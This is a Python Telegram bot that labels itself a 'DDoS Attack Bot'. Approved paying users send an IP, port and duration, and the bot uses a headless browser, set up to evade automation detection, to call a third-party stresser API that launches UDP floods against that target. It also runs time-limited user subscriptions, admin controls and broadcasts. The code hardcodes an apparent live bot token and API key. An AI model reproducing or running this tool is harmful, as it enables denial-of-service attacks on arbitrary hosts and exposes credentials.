import telebot
import time
import threading
import logging
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
import json
import os
from datetime import datetime, timedelta

logging.basicConfig(filename='bot.log', level=logging.DEBUG)

bot = telebot.TeleBot('6921680287:AAEf00gIRvZxLbI25MPCVilc_YNvEd2wXKk')
owner_id = "6281757332"
admin_ids = ["1095303717", "6281757332"]  # Added owner as admin

USER_FILE = "users.txt"
user_last_attack = {}
user_expiry = {}  # Store user expiry times

API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"
METHOD = "UDP-BIG"

driver = None
driver_lock = threading.Lock()

def get_driver():
    global driver
    with driver_lock:
        if driver is None:
            chrome_options = Options()
            chrome_options.add_argument('--headless=new')
            chrome_options.add_argument('--no-sandbox')
            chrome_options.add_argument('--disable-dev-shm-usage')
            chrome_options.add_argument('--disable-gpu')
            chrome_options.add_argument('--window-size=1920,1080')
            chrome_options.add_argument('--disable-blink-features=AutomationControlled')
            chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
            chrome_options.add_experimental_option('useAutomationExtension', False)
            chrome_options.add_argument('user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
            
            driver = webdriver.Chrome(options=chrome_options)
            driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
        return driver

def read_users():
    """Read users with their expiry times"""
    users = {}
    try:
        with open(USER_FILE, "r") as f:
            for line in f.readlines():
                if line.strip():
                    parts = line.strip().split()
                    if len(parts) == 2:
                        user_id, expiry = parts
                        users[user_id] = expiry
                    else:
                        users[parts[0]] = None
        return users
    except:
        return {}

def save_users(users_dict):
    """Save users with their expiry times"""
    try:
        with open(USER_FILE, "w") as f:
            for user_id, expiry in users_dict.items():
                if expiry:
                    f.write(f"{user_id} {expiry}\n")
                else:
                    f.write(f"{user_id}\n")
    except:
        pass

def is_user_approved(user_id):
    """Check if user is approved and not expired"""
    users = read_users()
    if user_id == owner_id:
        return True
    
    if user_id not in users:
        return False
    
    expiry = users.get(user_id)
    if expiry:
        try:
            expiry_date = datetime.strptime(expiry, "%Y-%m-%d %H:%M:%S")
            if datetime.now() > expiry_date:
                # User expired, remove them
                remove_user(user_id)
                return False
        except:
            pass
    
    return True

def remove_user(user_id):
    """Remove user from file"""
    users = read_users()
    if user_id in users:
        del users[user_id]
        save_users(users)
        return True
    return False

def add_user_with_expiry(user_id, days=30):
    """Add user with expiry date"""
    users = read_users()
    expiry_date = datetime.now() + timedelta(days=days)
    users[user_id] = expiry_date.strftime("%Y-%m-%d %H:%M:%S")
    save_users(users)
    return expiry_date

def get_user_info(user_id):
    """Get user information"""
    users = read_users()
    if user_id == owner_id:
        return "Owner (Permanent Access)"
    
    if user_id in users:
        expiry = users[user_id]
        if expiry:
            expiry_date = datetime.strptime(expiry, "%Y-%m-%d %H:%M:%S")
            remaining = expiry_date - datetime.now()
            days = remaining.days
            hours = remaining.seconds // 3600
            return f"Approved - Expires in {days}d {hours}h"
        return "Approved (No Expiry)"
    return "Not Approved"

def send_attack_with_selenium(target, port, time_duration):
    try:
        url = f"https://satellitestress.st/api/v1/attack/start?key={API_KEY}&host={target}&port={port}&time={time_duration}&method={METHOD}"
        
        driver = get_driver()
        driver.get(url)
        time.sleep(3)
        
        body_text = driver.find_element(By.TAG_NAME, "body").text
        
        try:
            data = json.loads(body_text)
            if data.get("success"):
                return True, f"✅ Attack sent! ID: {data.get('attackId')}"
            else:
                return False, f"❌ Error: {data.get('message', 'Unknown error')}"
        except:
            if 'success' in body_text.lower():
                return True, "✅ Attack sent successfully!"
            return False, f"❌ Response: {body_text[:100]}"
                
    except Exception as e:
        return False, f"❌ Error: {str(e)}"

@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    if not is_user_approved(user_id):
        bot.reply_to(message, "❌ Unauthorized! Contact owner: @Owner")
        return
    
    # Check cooldown (30 seconds between attacks)
    if user_id in user_last_attack:
        time_passed = time.time() - user_last_attack[user_id]
        if time_passed < 30:
            remaining = int(30 - time_passed)
            bot.reply_to(message, f"⏰ Please wait {remaining} seconds between attacks!")
            return
    
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "📝 Usage: /attack <IP> <PORT> <TIME>\n💡 Example: /attack 85.234.91.228 80 60\n⏱️ Max time: 240 seconds")
        return
    
    target, port, duration = parts[1], parts[2], parts[3]
    
    try:
        port = int(port)
        duration = int(duration)
        if duration > 240:
            bot.reply_to(message, "❌ Max time is 240 seconds!")
            return
        if duration < 10:
            bot.reply_to(message, "❌ Min time is 10 seconds!")
            return
    except:
        bot.reply_to(message, "❌ Port and time must be numbers!")
        return
    
    # Update last attack time
    user_last_attack[user_id] = time.time()
    
    bot.reply_to(message, f"🚀 Attack sent to {target}:{port} for {duration}s!\n⏳ Processing...")
    
    # Send attack in background thread
    def attack_thread():
        success, msg = send_attack_with_selenium(target, port, duration)
        bot.send_message(message.chat.id, msg)
    
    threading.Thread(target=attack_thread).start()

@bot.message_handler(commands=['adduser'])
def add_user(message):
    """Add a new user with expiry (Owner/Admin only)"""
    if str(message.chat.id) != owner_id and str(message.chat.id) not in admin_ids:
        bot.reply_to(message, "❌ Only owner and admins can add users!")
        return
    
    parts = message.text.split()
    if len(parts) < 2:
        bot.reply_to(message, "📝 Usage: /adduser <user_id> [days]\n💡 Example: /adduser 123456789 30\n(default: 30 days)")
        return
    
    user_id = parts[1]
    days = 30
    if len(parts) >= 3:
        try:
            days = int(parts[2])
            if days < 1:
                days = 1
            if days > 365:
                days = 365
        except:
            bot.reply_to(message, "❌ Days must be a number!")
            return
    
    # Check if user already exists
    users = read_users()
    if user_id in users:
        bot.reply_to(message, f"⚠️ User {user_id} already exists! Use /removeuser first if you want to readd.")
        return
    
    expiry_date = add_user_with_expiry(user_id, days)
    bot.reply_to(message, f"✅ User {user_id} added successfully!\n📅 Expires on: {expiry_date.strftime('%Y-%m-%d %H:%M:%S')}\n⏰ Valid for {days} days")

@bot.message_handler(commands=['removeuser'])
def remove_user_cmd(message):
    """Remove a user (Owner/Admin only)"""
    if str(message.chat.id) != owner_id and str(message.chat.id) not in admin_ids:
        bot.reply_to(message, "❌ Only owner and admins can remove users!")
        return
    
    parts = message.text.split()
    if len(parts) != 2:
        bot.reply_to(message, "📝 Usage: /removeuser <user_id>\n💡 Example: /removeuser 123456789")
        return
    
    user_id = parts[1]
    
    if user_id == owner_id:
        bot.reply_to(message, "❌ Cannot remove the owner!")
        return
    
    if remove_user(user_id):
        bot.reply_to(message, f"✅ User {user_id} removed successfully!")
    else:
        bot.reply_to(message, f"❌ User {user_id} not found!")

@bot.message_handler(commands=['users'])
def list_users(message):
    """List all approved users (Owner/Admin only)"""
    if str(message.chat.id) != owner_id and str(message.chat.id) not in admin_ids:
        bot.reply_to(message, "❌ Only owner and admins can view users!")
        return
    
    users = read_users()
    if not users:
        bot.reply_to(message, "📋 No approved users found!")
        return
    
    user_list = "📋 **Approved Users**\n\n"
    user_list += f"👑 Owner: {owner_id}\n\n"
    user_list += "✅ **Approved Users:**\n"
    
    for user_id, expiry in users.items():
        if expiry:
            expiry_date = datetime.strptime(expiry, "%Y-%m-%d %H:%M:%S")
            remaining = expiry_date - datetime.now()
            days = remaining.days
            hours = remaining.seconds // 3600
            user_list += f"🆔 {user_id} - Expires in {days}d {hours}h\n"
        else:
            user_list += f"🆔 {user_id} - No expiry\n"
    
    if len(user_list) > 4000:
        user_list = user_list[:4000] + "..."
    
    bot.reply_to(message, user_list)

@bot.message_handler(commands=['info'])
def user_info(message):
    """Get info about yourself or another user"""
    user_id = str(message.chat.id)
    
    if len(message.text.split()) > 1 and (user_id == owner_id or user_id in admin_ids):
        target_id = message.text.split()[1]
    else:
        target_id = user_id
    
    info = get_user_info(target_id)
    bot.reply_to(message, f"📊 **User Info**\n🆔 ID: {target_id}\n📌 Status: {info}")

@bot.message_handler(commands=['renew'])
def renew_user(message):
    """Renew a user's access (Owner/Admin only)"""
    if str(message.chat.id) != owner_id and str(message.chat.id) not in admin_ids:
        bot.reply_to(message, "❌ Only owner and admins can renew users!")
        return
    
    parts = message.text.split()
    if len(parts) < 2:
        bot.reply_to(message, "📝 Usage: /renew <user_id> [days]\n💡 Example: /renew 123456789 30\n(default: 30 days)")
        return
    
    user_id = parts[1]
    days = 30
    if len(parts) >= 3:
        try:
            days = int(parts[2])
            if days < 1:
                days = 1
            if days > 365:
                days = 365
        except:
            bot.reply_to(message, "❌ Days must be a number!")
            return
    
    users = read_users()
    if user_id not in users:
        bot.reply_to(message, f"❌ User {user_id} not found! Use /adduser first.")
        return
    
    expiry_date = add_user_with_expiry(user_id, days)
    bot.reply_to(message, f"✅ User {user_id} renewed!\n📅 New expiry: {expiry_date.strftime('%Y-%m-%d %H:%M:%S')}\n⏰ Valid for {days} more days")

@bot.message_handler(commands=['broadcast'])
def broadcast(message):
    """Send message to all users (Owner/Admin only)"""
    if str(message.chat.id) != owner_id and str(message.chat.id) not in admin_ids:
        bot.reply_to(message, "❌ Only owner and admins can broadcast!")
        return
    
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, "📝 Usage: /broadcast <message>\n💡 Example: /broadcast Server maintenance soon!")
        return
    
    msg = parts[1]
    users = read_users()
    success_count = 0
    
    bot.reply_to(message, f"📢 Broadcasting to {len(users)} users...")
    
    for user_id in users:
        try:
            bot.send_message(user_id, f"📢 **Broadcast Message**\n\n{msg}")
            success_count += 1
            time.sleep(0.1)  # Avoid rate limiting
        except:
            pass
    
    bot.reply_to(message, f"✅ Broadcast sent to {success_count}/{len(users)} users")

@bot.message_handler(commands=['start'])
def start_cmd(message):
    user_id = str(message.chat.id)
    status = get_user_info(user_id)
    
    help_text = f"""🔥 **DDoS Attack Bot** 🔥

👋 Welcome {message.from_user.first_name}!

📊 **Your Status:** {status}

📝 **Commands:**

💥 **Attack Commands:**
/attack <IP> <PORT> <TIME> - Launch attack (max 240s)

👑 **Admin Commands (Owner/Admin only):**
/adduser <user_id> [days] - Add user with expiry
/removeuser <user_id> - Remove user
/renew <user_id> [days] - Renew user access
/users - List all approved users
/broadcast <message> - Send message to all users

ℹ️ **Info Commands:**
/info [user_id] - Get user information
/start - Show this menu

⚡ **Example Attack:**
/attack 85.234.91.228 80 60

⚠️ **Max attack time: 240 seconds**
⏰ **Cooldown: 30 seconds between attacks**

Bot is ready! 🚀"""
    
    bot.reply_to(message, help_text, parse_mode='Markdown')

@bot.message_handler(commands=['help'])
def help_cmd(message):
    start_cmd(message)

@bot.message_handler(commands=['status'])
def bot_status(message):
    """Check bot status"""
    users = read_users()
    driver_status = "✅ Active" if driver else "⏸️ Not initialized"
    
    status_text = f"""🤖 **Bot Status**

🟢 Bot: Online
🌐 Driver: {driver_status}
👥 Total Users: {len(users)}
⚡ Cooldown: 30 seconds
⏱️ Max Attack: 240 seconds

📊 **Active Users:**
"""
    
    # Count active users (attacked in last 5 minutes)
    active_users = 0
    for uid, last_time in user_last_attack.items():
        if time.time() - last_time < 300:  # Last 5 minutes
            active_users += 1
    
    status_text += f"🔥 Recent Active: {active_users}\n"
    
    bot.reply_to(message, status_text, parse_mode='Markdown')

# Error handler
@bot.message_handler(func=lambda message: True)
def handle_unknown(message):
    if message.text.startswith('/'):
        bot.reply_to(message, "❌ Unknown command! Use /help for available commands.")

# Clean up driver on exit
import atexit
def cleanup():
    global driver
    if driver:
        driver.quit()

atexit.register(cleanup)

print("🤖 Bot Started Successfully!")
print(f"👑 Owner ID: {owner_id}")
print(f"👥 Admin IDs: {admin_ids}")
print(f"📁 User file: {USER_FILE}")
print("=" * 50)
print("✅ Commands available:")
print("   /attack - Launch attack")
print("   /adduser - Add user")
print("   /removeuser - Remove user")
print("   /users - List users")
print("   /renew - Renew user")
print("   /broadcast - Broadcast message")
print("   /info - User info")
print("   /status - Bot status")
print("=" * 50)

while True:
    try:
        bot.polling(none_stop=True, interval=1, timeout=20)
    except Exception as e:
        print(f"❌ Error: {e}")
        time.sleep(5)